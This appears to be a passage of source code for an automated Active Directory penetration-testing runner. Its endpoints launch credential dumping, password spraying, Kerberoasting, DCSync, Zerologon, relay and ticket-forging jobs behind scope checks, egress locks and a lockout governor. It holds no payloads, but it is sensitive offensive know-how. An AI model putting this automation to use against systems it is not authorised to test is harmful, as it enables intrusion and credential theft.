        """The hosts, and for a Kerberos login the domain controller too: the job asks the KDC."""
        targets = [_address(host, "snaffle needs the hosts") for host in req.hosts]
        if req.kerberos():
            targets.append(_address(req.domain_controller,
                                    "snaffle with a Kerberos login needs the domain controller"))
        return targets

    def _pullfile_targets(req: pullfile.PullRequest) -> list[str]:
        """The hosts, and for a Kerberos login the domain controller too: the job asks the KDC."""
        targets = [_address(host, "pullfile needs the hosts") for host in req.login.hosts]
        if req.login.kerberos():
            targets.append(_address(req.login.domain_controller,
                                    "pullfile with a Kerberos login needs the domain controller"))
        return targets

    def _secretsdump_targets(req: secretsdump.SecretsDumpRequest) -> list[str]:
        """The host, and for a Kerberos login the domain controller too: the job talks to the KDC."""
        targets = [_address(req.host, "secretsdump needs the host")]
        if req.kerberos():
            targets.append(_address(req.dc_ip, "secretsdump with a Kerberos login needs the domain controller"))
        return targets

    def _resolve_targets(req: resolver.ResolveRequest) -> list[str]:
        """The DC is the only thing asked: its DNS answers, and no host is contacted."""
        return [_address(req.nameserver, "resolve needs the domain controller whose DNS is asked")]

    def _crack_targets(req: cracker.CrackRequest) -> list[str]:
        """Cracking sends nothing, but the plan still has a policy target -- where the hashes came
        from -- so scope and autonomy govern it like every other acting plan."""
        return [_address(req.target, "crack needs the address the hashes came from")]

    def _nopac_targets(req: nopac.NopacRequest) -> list[str]:
        return [_address(req.dc_ip, "nopac needs dc_ip")]

    def _zerologon_targets(req: zerologon.ZerologonRequest) -> list[str]:
        return [_address(req.host, "zerologon needs the host")]

    async def _gate(targets: list[str], action_class: ActionClass, *, read: bool,
                   cap: bool = True, egress: bool = True) -> dict:
        """The one preamble for every job endpoint: an independent policy check (the runner never
        trusts its caller), the parallel-job cap, and the egress lock with its route pin.

        Fails closed: a request with no address this runner can check sends nothing. There is no
        endpoint that goes around this, because there is no second copy of it to forget.
        `read` (the auth_traverse class) needs an explicit allow. An intrusive tool only blocks on a
        hard DENY -- excluded, out of scope, outside the window: on an in-scope host it is an ASK,
        and the core resolved that approval before dispatching, which the runner cannot see.
        Returns the egress record, which the job checks again when it ends. `cap=False` only for
        the relay endpoints, which are not jobs and keep a listener cap of their own. `cap=False,
        egress=False` for the one job that sends no packet (crack): the hard DENY on where its
        hashes came from is the whole check, and a run that lasts for hours must not hold one of
        the slots the tools that do send need."""
        if not targets:
            raise HTTPException(409, "the request names no address this runner can check. Nothing was sent.")
        engine = ScopeEngine(load_scope(resolve_engagement_dir(settings) / "scope.yaml"))
        for target in targets:
            decision = engine.evaluate(target, action_class)
            blocked = decision.verdict is not Verdict.allow if read else decision.verdict is Verdict.deny
            if blocked:
                raise HTTPException(403, f"{target}: {decision.rule} ({decision.reason})")
        if cap and sum(1 for j in jobs.values() if j["status"] == "running") >= settings.max_parallel_jobs:
            raise HTTPException(429, "too many jobs running")
        if not egress:
            return {"_targets": list(targets)}
        egress = await gate()
        interface = egress.get("interface")
        if not egress.get("locked") or egress.get("problem") or not interface:
            raise HTTPException(409, f"egress lock: {egress.get('problem') or 'not active'}. Nothing was sent.")
        # the gate locks what the scope file said when it last read it, a moment ago. The runner
        # holds the scope as it is now: in the seconds after an engagement is switched, the two
        # can differ, and a target of the new engagement routed through the old one's tunnel
        # would leave by it, under the old one's approval
        if engine.config.egress.adapter and egress.get("selected") != engine.config.egress.adapter:
            raise HTTPException(
                409, f"egress lock is set for {egress.get('selected')!r} but the scope says "
                f"{engine.config.egress.adapter!r}: the gate has not picked up the scope yet. Nothing was sent.")
        pivot_adapters = {
            p["interface"]: list(p.get("cidrs") or [])
            for p in (egress.get("pivots") or [])
            if p.get("state") == "active" and p.get("interface")
        }
        wrong, matched = classify_target_routes(targets, await routes(), interface, pivot_adapters=pivot_adapters)
        if wrong:
            # a route into a pivot that is not up yet (or any more) says so, instead of reading
            # like a leak through a foreign adapter
            states = {p.get("interface"): p.get("state") for p in (egress.get("pivots") or []) if p.get("interface")}
            wrong = [_not_up(problem, states) for problem in wrong]
            more = f" (and {len(wrong) - 5} more)" if len(wrong) > 5 else ""
            raise HTTPException(409, f"egress lock: {'; '.join(wrong[:5])}{more}. Nothing was sent.")
        return {**egress, "_matched_interfaces": sorted(matched), "_targets": list(targets)}

    def _write_ccache(workdir: Path, ccache_b64: str) -> None:
        """The job's ticket, as the file tool_env names in KRB5CCNAME: inside the workspace, so that
        it is shredded with it and no other job can read it."""
        try:
            raw = base64.b64decode(ccache_b64, validate=True)
        except ValueError:
            raise HTTPException(422, "ccache_b64: a Kerberos credential cache, base64") from None
        if not raw.startswith(b"\x05\x04"):
            raise HTTPException(422, "ccache_b64: not a Kerberos credential cache (it does not begin with 05 04)")
        if len(raw) > tickets.MAX_CCACHE:
            raise HTTPException(413, "the credential cache is too large")
        path = workdir / CCACHE_NAME
        path.write_bytes(raw)
        path.chmod(0o600)

    def _declared() -> lockout.Declared:
        """The lockout limits the operator declared, read from the engagement's scope file by the
        runner itself. No request carries them."""
        return lockout.Declared.from_scope(load_scope(resolve_engagement_dir(settings) / "scope.yaml").lockout)

    def _login(request) -> lockout.Login | None:
        """Who the request logs in as, or None when it logs in as nobody. A request that holds a
        login's secret and does not say whose is refused here, before a job exists."""
        try:
            return lockout.login_of(request, _declared())
        except lockout.LockoutError as exc:
            raise HTTPException(409, f"lockout governor: {exc}. Nothing was sent.") from None

    async def _read_policy(job: dict, workdir: Path, scope: str, login: lockout.Login) -> lockout.Limit | None:
        """Ask the domain controller the request names for its lockout policy, over an anonymous
        session. A read that failed, or that is not complete and consistent, is no read."""
        probe = {"id": job["id"], "status": "running", "stderr": ""}
        try:
            argv = spray.passpol_argv_for(login.protocol, login.read_from, scope[len(lockout.DOMAIN):])
        except ValueError:
            return None
        out = await _exec_nxc(probe, argv, workdir=workdir)
        if "host_facts" in probe:
            job["host_facts"] = probe["host_facts"]
        if out is None or probe.get("returncode") != 0 or job["status"] != "running":
            return None
        threshold = spray.parse_pass_pol(out)
        if threshold is None:
            return None
        # A window that could not be read is taken to be the longest a domain can set.
        window = lockout.parse_window(out) or lockout.MAX_WINDOW_S
        governor.ledger.remember_limit(scope, threshold, window, str(login.read_from))
        return lockout.Limit(threshold, window, "read")

    async def _read_counts(job: dict, workdir: Path, scope: str, login: lockout.Login,
                           limit: lockout.Limit) -> lockout.Limit:
        """Read, with a login that is known to work, what the domain itself counts against each
        account (badPwdCount, lockoutTime) and its policy as the directory holds it. The reader's
        own login is counted like any other. Anything that goes wrong here leaves the ledger as
        the only word, which is where it started."""
        reader = login.reader
        if reader is None and login.own is not None and len(login.accounts) == 1 \
                and governor.ledger.proven(login.accounts[0]):
            reader = login.own  # the job's own login, once this ledger has seen it accepted
        if reader is None:
            return limit
        account = lockout.Account(scope, reader["username"].lower())
        permit = governor.ledger.reserve(f"{job['id']}:read", [account], reader["kind"], {scope: limit})
        if not permit.sent:
            return limit
        names = [a.name for a in login.accounts if a.scope == scope]
        probe = {"id": job["id"], "status": "running", "stderr": ""}
        out = await _exec(probe, lockout_read.argv(), workdir=workdir, redact=set(login.secrets) | reader["secrets"],
                          stdin_text=lockout_read.question(str(login.read_from), scope[len(lockout.DOMAIN):], reader, names))
        answer = lockout_read.parse(out) if out is not None and probe.get("returncode") == 0 else None
        if answer is None or job["status"] != "running":
            return limit
        governor.ledger.accept(permit, [account])  # the directory answered: the login was accepted
        for name, (bad, locked) in answer.accounts.items():
            governor.ledger.observe(lockout.Account(scope, name), bad, locked)
        if answer.threshold is not None and answer.window_s is not None:
            governor.ledger.remember_limit(scope, answer.threshold, answer.window_s, str(login.read_from))
            read = lockout.Limit(answer.threshold, answer.window_s, "read")
            return lockout.strictest(read, _declared().for_scope(scope)) or limit
        return limit

    async def _admit(job: dict, workdir: Path, login: lockout.Login, checked: set[str]) -> lockout.Decision:
        """Find the limit for each place the job logs in to, then let the ledger choose.

        The limit is the stricter of what the domain says and what the operator declared. The
        domain is asked only at the address the request names as its controller, and only if the
        gate checked that address for this job. Nothing known and nothing declared: no limit, and
        the ledger skips every account of that scope."""
        governor.ledger.must_be_seeded()
        declared = _declared()
        limits: dict[str, lockout.Limit | None] = {}
        reasons: dict[str, str] = {}
        for scope in login.scopes:
            read = governor.ledger.read_limit(scope)
            can_ask = scope.startswith(lockout.DOMAIN) and login.read_from is not None and str(login.read_from) in checked
            if read is None and can_ask:
                read = await _read_policy(job, workdir, scope, login)
            limit = lockout.strictest(read, declared.for_scope(scope))
            where = scope.split(":", 1)[1]
            if limit is None:
                reasons[scope] = (f"could not read the account-lockout policy of {where}, and scope.yaml declares "
                                  "none; refusing to send without proof of headroom")
            elif limit.threshold and limit.threshold - lockout.MARGIN < 1:
                reasons[scope] = (f"the lockout threshold of {where} is {limit.threshold}: one wrong password "
                                  "would leave no attempt to spare")
                limit = None
            elif can_ask and (login.reader is not None or read is None):
                # A spray that was given a reader asks the directory about its accounts every
                # time. Any other job asks only to learn a policy the anonymous read did not give.
                limit = await _read_counts(job, workdir, scope, login, limit)
            limits[scope] = limit
        return governor.ledger.reserve(job["id"], login.accounts, login.kind, limits, reasons, attempts=login.attempts)

    # A result that only an accepted login can have produced: data read back over the session.
    # A tool whose result is not listed here keeps counting unless NetExec itself said "[+]".
    _PROOF_BY_RESULT = ("hashes", "zip_b64", "findings", "creds")

    def _governed(login: lockout.Login, steps, checked: set[str], result_key: str):
        """Wrap a job's coroutine in the governor: wait for the domain's turn, be admitted, run,
        and say afterwards which logins were proven. This is the only way a job that logs in is
        started, so there is no tool that can leave it out."""
        async def governed(job: dict, workdir: Path) -> None:
            nothing = "Nothing was sprayed." if login.many else "Nothing was sent."
            guard = "lockout guard" if login.many else "lockout governor"
            waiting.add(job["id"])
            try:
                async with governor.turn(login.scopes):
                    waiting.discard(job["id"])
                    if job["status"] != "running":
                        return
                    try:
                        decision = await _admit(job, workdir, login, checked)
                    except lockout.LockoutError as exc:
                        job.update(status="failed", stderr=f"{guard}: {exc}. {nothing}")
                        return
                    job["lockout"] = decision.public()
                    if job["status"] != "running":
                        return
                    if not decision.sent:
                        whys = list(dict.fromkeys(skip["why"] for skip in decision.skipped))
                        if login.many and decision.limits:
                            # every account is at its limit: nothing was tried, which is a result
                            job["guard"] = "every account was skipped: " + "; ".join(whys[:3])
                            job["status"] = "done"
                        else:
                            job.update(status="failed", stderr=f"{guard}: {'; '.join(whys[:3])}. {nothing}")
                        return
                    if "guard" in job:
                        job["guard"] = "; ".join(
                            f"{scope.split(':', 1)[1]}: threshold {limit.threshold} ({limit.source})"
                            for scope, limit in decision.limits.items())
                    permits[job["id"]] = decision
                    try:
                        await steps(job, workdir)
                    finally:
                        permits.pop(job["id"], None)
                        seen = proofs.pop(job["id"], set())
                        if job["status"] == "done" and job.get(result_key) and result_key in _PROOF_BY_RESULT \
                                and not login.many:
                            seen |= {account.name for account in decision.sent}
                        with contextlib.suppress(lockout.LockoutError):
                            governor.ledger.accept(decision, [a for a in decision.sent if a.name in seen])
                        job["lockout"] = decision.public()
            finally:
                waiting.discard(job["id"])
                stderr = job.get("stderr")
                if stderr and login.secrets:
                    job["stderr"] = _star(stderr, set(login.secrets))
        return governed

    def _start(request, egress: dict, result_key: str, argv: list[str], steps, *, initial=None,
               memory: bool = False, extra: dict | None = None, ticket: str | None = None) -> dict:
        """Register one job, give it a workspace of its own, and run it under supervision.

        `request` is the request the job was made from. If it logs in, the job is run inside the
        lockout governor: there is no argument that says otherwise, and no caller decides it.

        The supervisor is what makes two guarantees structural instead of per-tool:
          * the workspace is shredded when the job ends, however it ends -- no tool's own error
            handling can skip it;
          * a job that raises, or returns without saying how it went, ends "failed". It is never
            left wedged in "running" (the core would poll it forever).
        and one promise survives a failure:
          * a job that changed the directory and did not get to revert says so in its stderr even
            when the job failed, so the operator is told about the open window. The core reads the
            stderr of a failed job; it does not read its result.

        `steps(job, workdir)` is the tool's coroutine. argv is the masked command the job stores.
        `initial` is the job's empty result (the right type for result_key); `extra` holds any
        further result fields it starts out with; `memory` keeps the workspace off the disk.
        `ticket` is a Kerberos credential cache (base64) the job logs in with: it is written into
        the workspace before anything starts, so that the first tool already finds KRB5CCNAME.
        """
        login = _login(request)
        if login is not None:
            steps = _governed(login, steps, set(egress.get("_targets") or ()), result_key)
        _expire(jobs, settings.job_retention_s, set(holds))
        job_id = uuid.uuid4().hex[:12]
        try:
            workdir = _workspace(job_id, memory=memory)
        except OSError as exc:
            raise HTTPException(507, f"could not create the job's workspace: {exc}")
        job = {
            "id": job_id, "status": "running", "argv": argv, "stderr": "",
            result_key: initial, "returncode": None,
            "started": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        }
        job.update(extra or {})
        if ticket:
            try:
                _write_ccache(workdir, ticket)
            except HTTPException:
                _shred(workdir)
                raise
        jobs[job_id] = job

        task = asyncio.get_running_loop().create_task(
            _supervise(job, workdir, steps, result_key=result_key, initial=initial, procs=procs, ended=_job_ended))
        tasks.add(task)
        task.add_done_callback(tasks.discard)
        return {"id": job_id, "argv": job["argv"]}

    # Every endpoint below is the same two lines: the gate, then a supervised job. To add a tool:
    # a targets helper (an address, or it refuses), the run_* coroutine, and one endpoint.

    @app.post("/collect")
    async def create_collection(request: sharphound.SharphoundRequest) -> dict:
        egress = await _gate(_collect_targets(request), request.action_class(), read=True)
        return _start(request, egress, "zip_b64", sharphound.build_argv(request, mask=True),
                      lambda job, wd: run_collect(job, wd, request, egress), initial="",
                      ticket=request.ccache_b64)

    @app.post("/enum")
    async def create_enum(request: netexec.ReconSpec) -> dict:
        egress = await _gate(_enum_targets(request), request.action_class(), read=True)
        return _start(request, egress, "users", netexec.build_argv(request, request.user_source),
                      lambda job, wd: run_enum(job, wd, request, egress),
                      initial=[], extra={"hashes": []})

    @app.post("/certipy")
    async def create_certipy(request: certipy.CertipyFindRequest) -> dict:
        egress = await _gate(_certipy_targets(request), request.action_class(), read=True)
        return _start(request, egress, "findings", certipy.build_argv(request, mask=True),
                      lambda job, wd: run_certipy(job, wd, request, egress), initial=[],
                      ticket=request.ccache_b64)

    @app.post("/certipy_esc")
    async def create_certipy_esc(request: certipy.CertipyReqRequest) -> dict:
        egress = await _gate(_certipy_targets(request), request.action_class(), read=False)
        return _start(request, egress, "esc", certipy.build_req_argv(request, mask=True),
                      lambda job, wd: run_certipy_esc(job, wd, request, egress), memory=True,
                      ticket=request.ccache_b64)

    @app.post("/certipy_adwrite")
    async def create_certipy_adwrite(request: certipy.CertipyAdWriteRequest) -> dict:
        egress = await _gate(_certipy_targets(request), request.action_class(), read=False)
        return _start(request, egress, "adwrite", certipy.build_adwrite_setup_argv(request, mask=True),
                      lambda job, wd: run_certipy_adwrite(job, wd, request, egress), memory=True,
                      ticket=request.ccache_b64)

    @app.post("/kerberoast")
    async def create_kerberoast_job(request: kerberoast.KerberoastRequest) -> dict:
        egress = await _gate(_kerberoast_targets(request), request.action_class(), read=False)
        return _start(request, egress, "hashes", kerberoast.build_argv(request, mask=True),
                      lambda job, wd: run_kerberoast(job, wd, request, egress), initial=[],
                      ticket=request.ccache_b64)

    @app.post("/spray")
    async def create_spray_job(request: spray.SprayRequest) -> dict:
        # The lockout guard is enforced inside run_spray, below this gate.
        egress = await _gate(_spray_targets(request), request.action_class(), read=False)
        return _start(request, egress, "valid", spray.build_argv(request, userfile="users.txt", mask=True),
                      lambda job, wd: run_spray(job, wd, request, egress),
                      initial=[], extra={"guard": ""})

    @app.post("/gpp")
    async def create_gpp_job(request: gpp.GppRequest) -> dict:
        egress = await _gate(_gpp_targets(request), request.action_class(), read=True)
        return _start(request, egress, "creds", gpp.build_argv(request, request.modules[0], mask=True),
                      lambda job, wd: run_gpp(job, wd, request, egress), initial=[])

    @app.post("/spider")
    async def create_spider_job(request: spider.SpiderRequest) -> dict:
        egress = await _gate(_spider_targets(request), request.action_class(), read=True)
        return _start(request, egress, "findings", spider.build_argv(request, output_folder="<out>", mask=True),
                      lambda job, wd: run_spider(job, wd, request, egress), initial=[])

    @app.post("/dcsync")
    async def create_dcsync_job(request: dcsync.DcsyncRequest) -> dict:
        egress = await _gate(_dcsync_targets(request), request.action_class(), read=False)
        return _start(request, egress, "hashes", dcsync.build_argv(request, mask=True),
                      lambda job, wd: run_dcsync(job, wd, request, egress), initial=[])

    @app.post("/ldap_enum")
    async def create_ldap_enum(request: ldap_enum.LdapEnumRequest) -> dict:
        egress = await _gate(_ldap_enum_targets(request), request.action_class(), read=False)
        return _start(request, egress, "ldap_enum", ldap_enum.build_argv(request, mask=True),
                      lambda job, wd: run_ldap_enum(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/remote_exec")
    async def create_remote_exec(request: remote_exec.RemoteExecRequest) -> dict:
        egress = await _gate(_remote_exec_targets(request), request.action_class(), read=False)
        return _start(request, egress, "remote_exec", remote_exec.build_argv(request, mask=True),
                      lambda job, wd: run_remote_exec(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/delegation")
    async def create_delegation(request: delegation.DelegationRequest) -> dict:
        egress = await _gate(_delegation_targets(request), request.action_class(), read=False)
        argv = [delegation.BINARY[request.operation], *delegation.build_argv(request, mask=True)]
        return _start(request, egress, "delegation", argv, lambda job, wd: run_delegation(job, wd, request, egress),
                      memory=True, ticket=request.ccache_b64)

    @app.post("/shadowcred")
    async def create_shadowcred(request: shadowcred.ShadowCredRequest) -> dict:
        egress = await _gate(_shadowcred_targets(request), request.action_class(), read=False)
        return _start(request, egress, "shadowcred", shadowcred.build_add_argv(request, mask=True),
                      lambda job, wd: run_shadowcred(job, wd, request, egress), memory=True,
                      ticket=request.ccache_b64)

    @app.post("/dacl")
    async def create_dacl(request: dacl.DaclRequest) -> dict:
        egress = await _gate(_dacl_targets(request), request.action_class(), read=False)
        return _start(request, egress, "dacl", dacl.build_setup_argv(request, mask=True),
                      lambda job, wd: run_dacl(job, wd, request, egress))

    @app.post("/nxc_reads")
    async def create_nxc_reads(request: nxc_reads.NxcReadRequest) -> dict:
        egress = await _gate(_nxc_reads_targets(request), request.action_class(), read=False)
        return _start(request, egress, "nxc_reads", nxc_reads.build_argv(request, mask=True),
                      lambda job, wd: run_nxc_reads(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/gettgt")
    async def create_gettgt(request: gettgt.GetTgtRequest) -> dict:
        egress = await _gate(_gettgt_targets(request), request.action_class(), read=True)
        return _start(request, egress, "gettgt", [gettgt.BINARY, *gettgt.build_argv(request, mask=True)],
                      lambda job, wd: run_gettgt(job, wd, request, egress))

    @app.post("/cert_auth")
    async def create_cert_auth(request: certlogin.CertLoginRequest) -> dict:
        egress = await _gate(_cert_auth_targets(request), request.action_class(), read=True)
        return _start(request, egress, "cert_auth", certlogin.build_argv(request),
                      lambda job, wd: run_cert_auth(job, wd, request, egress))

    @app.post("/mssql")
    async def create_mssql(request: mssql.MssqlRequest) -> dict:
        egress = await _gate(_mssql_targets(request), request.action_class(),
                             read=request.operation in mssql.READS)
        return _start(request, egress, "mssql", mssql.build_argv(request, mask=True),
                      lambda job, wd: run_mssql(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/coerce")
    async def create_coercion(request: relay.CoerceRequest) -> dict:
        """A coercion as a plan's job (the relay session has its own endpoint for its listener). One
        NetExec run; the result is metadata only (which methods the victim was open to, how many
        succeeded): a coercion produces no secret."""
        egress = await _gate(_coerce_targets(request), request.action_class(), read=False)
        return _start(request, egress, "coerce", relay.build_coerce_argv(request, mask=True),
                      lambda job, wd: run_coerce(job, wd, request, egress))

    @app.post("/dns_records")
    async def create_dns_records(request: dnsrecords.DnsRecordsRequest) -> dict:
        egress = await _gate(_dns_records_targets(request), request.action_class(), read=True)
        return _start(request, egress, "dns_records", dnsrecords.build_dns_argv(request, mask=True),
                      lambda job, wd: run_dns_records(job, wd, request, egress))

    @app.post("/gpo_abuse")
    async def create_gpo_abuse(request: gpoabuse.GpoAbuseRequest) -> dict:
        egress = await _gate(_dns_records_targets(request), request.action_class(), read=False)
        return _start(request, egress, "gpo_abuse", gpoabuse.build_gpo_argv(request, mask=True),
                      lambda job, wd: run_gpo_abuse(job, wd, request, egress))

    @app.post("/esc5")
    async def create_esc5(request: esc5.Esc5Request) -> dict:
        egress = await _gate(_esc5_targets(request), request.action_class(), read=False)
        return _start(request, egress, "esc5", esc5.build_backup_argv(request, mask=True),
                      lambda job, wd: run_esc5(job, wd, request, egress), memory=True,
                      ticket=request.ccache_b64)

    @app.post("/ad_account")
    async def create_ad_account(request: adaccount.AccountRequest) -> dict:
        egress = await _gate(_ad_account_targets(request), request.action_class(),
                             read=request.action in adaccount.READS)
        return _start(request, egress, "ad_account", adaccount.build_argv(request, mask=True),
                      lambda job, wd: run_ad_account(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/addcomputer")
    async def create_addcomputer(request: addcomputer.AddComputerRequest) -> dict:
        egress = await _gate(_addcomputer_targets(request), request.action_class(), read=False)
        return _start(request, egress, "addcomputer", [addcomputer.BINARY, *addcomputer.build_argv(request, mask=True)],
                      lambda job, wd: run_addcomputer(job, wd, request, egress))

    @app.post("/lsass")
    async def create_lsass(request: lsass.LsassRequest) -> dict:
        egress = await _gate(_lsass_targets(request), request.action_class(), read=False)
        return _start(request, egress, "lsass", lsass.build_argv(request, mask=True),
                      lambda job, wd: run_lsass(job, wd, request, egress), initial=[],
                      ticket=request.ccache_b64)

    @app.post("/dpapi")
    async def create_dpapi(request: dpapi.DpapiRequest) -> dict:
        egress = await _gate(_dpapi_targets(request), request.action_class(), read=False)
        return _start(request, egress, "dpapi", dpapi.build_argv(request, mask=True),
                      lambda job, wd: run_dpapi(job, wd, request, egress), initial=[])

    @app.post("/ticketer")
    async def create_ticketer_job(request: ticketer.TicketerRequest) -> dict:
        egress = await _gate(_ticketer_targets(request), request.action_class(), read=False)
        return _start(request, egress, "ticketer", ticketer.build_argv(request, mask=True),
                      lambda job, wd: run_ticketer(job, wd, request, egress), memory=True)

    @app.post("/web")
    async def create_web(request: web.WebRequest) -> dict:
        """Pure-Python HTTP/API inspection: probe, map or one governed request. The addresses are
        gated (scope floor + egress lock) before the job starts; the injected Depot secret is in the
        request only, never in the job's displayed command, and is scrubbed from the result."""
        egress = await _gate(_web_targets(request), request.action_class(),
                             read=request.action_class() is not ActionClass.intrusive)
        return _start(request, egress, "web", web.render_command(request).split(" "),
                      lambda job, wd: run_web(job, wd, request, egress))

    @app.post("/plugin")
    async def create_plugin(request: PluginRequest) -> dict:
        """Run one plugin. The runner trusts nothing the core sent: it reads and verifies the plugin
        itself, starts nothing whose manifest is not the one the plan was approved with, applies
        the engagement's trust rule again (an approval withdrawn since the plan was made is
        withdrawn here), and renders the command from its own copy."""
        if settings.plugins_dir is None or not settings.plugins_dir.is_dir():
            raise HTTPException(409, "no plugin directory is configured on the runner (TH_PLUGINS_DIR). Nothing was sent.")
        engagement = resolve_engagement_dir(settings)
        try:
            plugin = plugins.load_plugin(plugins.plugin_dir(settings.plugins_dir, request.plugin_id))
            if not hmac.compare_digest(plugin.digest, request.expected_digest):
                raise HTTPException(
                    409, f"plugin {plugin.id} changed since this plan was made: its manifest is now "
                    f"{plugin.digest[:12]}..., the plan was approved for {request.expected_digest[:12]}.... Nothing was sent.")
            plugins.check_trust(plugin, load_scope(engagement / "scope.yaml").kind,
                                plugins.load_approved(engagement / plugins.APPROVED_NAME))
            if plugin.action_class is not request.action_class:
                raise HTTPException(409, f"plugin {plugin.id} is {plugin.action_class.value}, and the plan was "
                                    f"approved as {request.action_class.value}. Nothing was sent.")
            if request.secret and not plugin.secret_env:
                raise HTTPException(409, f"plugin {plugin.id} takes no secret (it declares no secret_env). Nothing was sent.")
            targets = []
            for target in request.targets:
                try:
                    ipaddress.ip_network(target, strict=False)
                except ValueError:
                    raise HTTPException(409, "plugin targets are addresses or networks, so scope and egress can be "
                                        "checked. Nothing was sent.") from None
                targets.append(target)
            runs = plugin_invocations(plugin, request.arguments, targets, cleanup=request.cleanup)
        except plugins.PluginTrustError as exc:
            raise HTTPException(403, f"{exc} Nothing was sent.") from None
        except plugins.PluginError as exc:
            raise HTTPException(409, f"{exc}. Nothing was sent.") from None
        egress = await _gate(targets, plugin.action_class,
                             read=plugin.action_class not in (ActionClass.intrusive, ActionClass.destructive))
        return _start(request, egress, "plugin", [f"plugin:{plugin.id}", *runs[0][1]],
                      lambda job, wd: run_plugin(job, wd, request, plugin, runs, egress), initial={})

    @app.post("/trust_abuse")
    async def create_trust_abuse(request: trust_abuse.TrustAbuseRequest) -> dict:
        egress = await _gate(_trust_abuse_targets(request), request.action_class(), read=False)
        return _start(request, egress, "trust_abuse", trust_abuse.build_argv(request, mask=True),
                      lambda job, wd: run_trust_abuse(job, wd, request, egress), memory=True)

    @app.post("/resolve")
    async def create_resolve(request: resolver.ResolveRequest) -> dict:
        egress = await _gate(_resolve_targets(request), resolver.ACTION_CLASS, read=False)
        return _start(request, egress, "resolve", resolver.build_argv(request),
                      lambda job, wd: run_resolve(job, wd, request, egress), initial={})

    @app.post("/fileread")
    async def create_fileread(request: fileread.FileReadRequest) -> dict:
        # An authenticated read (auth_traverse): the scope policy must allow it outright.
        egress = await _gate(_fileread_targets(request), fileread.ACTION_CLASS, read=True)
        shown = fileread.build_argv(request, request.files[0], commands_path="<workspace>/cmds.txt", mask=True)
        return _start(request, egress, "fileread", shown,
                      lambda job, wd: run_fileread(job, wd, request, egress),
                      initial={"host": request.host, "files": [], "records": [], "counts": {}, "credentials": 0,
                               "guest": False},
                      ticket=request.ccache_b64)

    @app.post("/keyscan")
    async def create_keyscan(request: KeyscanRequest) -> dict:
        # A passive lookup: the scope policy must allow the host outright.
        egress = await _gate(_keyscan_targets(request), nmap.ACTION_CLASS, read=True)
        return _start(request, egress, "keyscan", " ".join(keyscan_argv(request)),
                      lambda job, wd: run_keyscan(job, wd, request, egress), initial={"host_keys": []})

    @app.post("/snaffle")
    async def create_snaffle(request: snaffle.SnaffleRequest) -> dict:
        # An authenticated read (auth_traverse): the scope policy must allow it outright.
        # SMB and NFS alike are auth_traverse (the same files are exposed), read: allowed outright
        egress = await _gate(_snaffle_targets(request), request.action_class(), read=True)
        return _start(request, egress, "snaffle", snaffle.render_command(request),
                      lambda job, wd: run_snaffle(job, wd, request, egress),
                      initial={"hosts": request.hosts, "hits": [], "counts": {}, "total": 0, "eligible": 0,
                               "truncated": False, "stats": ""},
                      ticket=request.ccache_b64)     # a ticket login: into the workspace, as KRB5CCNAME names

    @app.post("/pullfile")
    async def create_pullfile(request: pullfile.PullRequest) -> dict:
        # An authenticated read (auth_traverse), as snaffle: nothing is written to the hosts.
        egress = await _gate(_pullfile_targets(request), request.action_class(), read=True)
        return _start(request, egress, "pullfile", pullfile.render_command(request),
                      lambda job, wd: run_pullfile(job, wd, request, egress),
                      initial={"hosts": request.login.hosts, "files": [], "pulled": 0, "bytes": 0, "refused": 0, "stats": ""},
                      ticket=request.login.ccache_b64)     # a ticket login: into the workspace, as KRB5CCNAME names

    @app.post("/secretsdump")
    async def create_secretsdump(request: secretsdump.SecretsDumpRequest) -> dict:
        egress = await _gate(_secretsdump_targets(request), request.action_class(), read=False)
        return _start(request, egress, "secretsdump", secretsdump.build_argv(request, mask=True),
                      lambda job, wd: run_secretsdump(job, wd, request, egress),
                      ticket=request.ccache_b64)

    @app.post("/crack")
    async def create_crack(request: cracker.CrackRequest) -> dict:
        # The scope policy's hard DENY on where the hashes came from, and nothing more: hashcat
        # sends no packet, so the egress lock is not its concern. One crack job at a time: two
        # would only split the same processors between them.
        egress = await _gate(_crack_targets(request), cracker.ACTION_CLASS, read=False, cap=False, egress=False)
        if problem := cracker.missing_files(request):
            raise HTTPException(409, problem)
        if any(j["status"] == "running" and "crack" in j for j in jobs.values()):
            raise HTTPException(409, "a crack job is already running; stop it first")
        return _start(request, egress, "crack", cracker.render_commands(request),
                      lambda job, wd: run_crack(job, wd, request), initial=cracker.new_result())

    @app.post("/nopac")
    async def create_nopac(request: nopac.NopacRequest) -> dict:
        egress = await _gate(_nopac_targets(request), request.action_class(), read=False)
        return _start(request, egress, "nopac", nopac.build_argv(request, mask=True),
                      lambda job, wd: run_nopac(job, wd, request, egress))

    @app.post("/zerologon")
    async def create_zerologon(request: zerologon.ZerologonRequest) -> dict:
        egress = await _gate(_zerologon_targets(request), request.action_class(), read=False)
        return _start(request, egress, "zerologon", zerologon.build_argv(request, mask=True),
                      lambda job, wd: run_zerologon(job, wd, request, egress))

    def _relay_targets(req: relay.RelayStartSpec) -> list[str]:
        """The addresses checked before a listener comes up: a relay's target; a Responder
        session's targets, which may be ranges (each written back as a strict network: no host bits)."""
        if responder.is_responder(req.scenario.value) or req.scenario is relay.Scenario.mitm6:
            out = []
            for target in req.targets:
                try:
                    out.append(str(ipaddress.ip_network(str(target).strip(), strict=True)))
                except ValueError:
                    raise HTTPException(409, f"{target} is not an address or a range with no host bits. Nothing was sent.")
            return out
        return [_address(req.relay_target, "the relay needs its target")]

    def _responder_ports_taken(mode: str) -> str:
        """Why a Responder session cannot start now ("" when it can): its poisoners are the only
        ones on three UDP ports, and its servers bind the same ports an NTLM relay's listener does.
        The second to start would lose them without a word, and a capture lost that way reads as
        "nothing came in"."""
        for other in relays.values():
            if other["status"] != "listening":
                continue
            other_mode = responder.mode_of(str(other.get("scenario")))
            if other_mode or mode != "listen":
                return f"the listener {other['id']} ({other.get('scenario')}) is up and holds what this one binds: stop it first"
        return ""

    def _nxc_reads_targets(req: nxc_reads.NxcReadRequest) -> list[str]:
        return [_address(req.host, "nxc_reads needs the host's address")]

    def _gettgt_targets(req: gettgt.GetTgtRequest) -> list[str]:
        return [_address(req.dc_ip, "a ticket request needs the domain controller's address")]

    def _cert_auth_targets(req: certlogin.CertLoginRequest) -> list[str]:
